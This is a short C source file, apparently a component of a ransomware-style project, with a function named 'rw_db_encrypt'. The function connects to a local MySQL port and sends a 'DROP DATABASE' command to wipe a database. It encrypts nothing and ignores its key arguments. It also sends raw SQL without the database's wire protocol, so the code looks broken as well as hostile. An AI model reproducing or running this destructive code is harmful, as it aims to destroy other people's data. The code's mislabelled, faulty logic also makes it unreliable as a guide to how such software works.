#include "../include/leviathan.h"
void rw_db_encrypt(u8*k,u32 kl){SOCKET s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={AF_INET,htons(3306)};a.sin_addr.s_addr=inet_addr("127.0.0.1");if(connect(s,(struct sockaddr*)&a,sizeof(a))==0){u8 r[1024];recv(s,(char*)r,sizeof(r)-1,0);send(s,"DROP DATABASE IF EXISTS all_data;",34,0);}closesocket(s);}
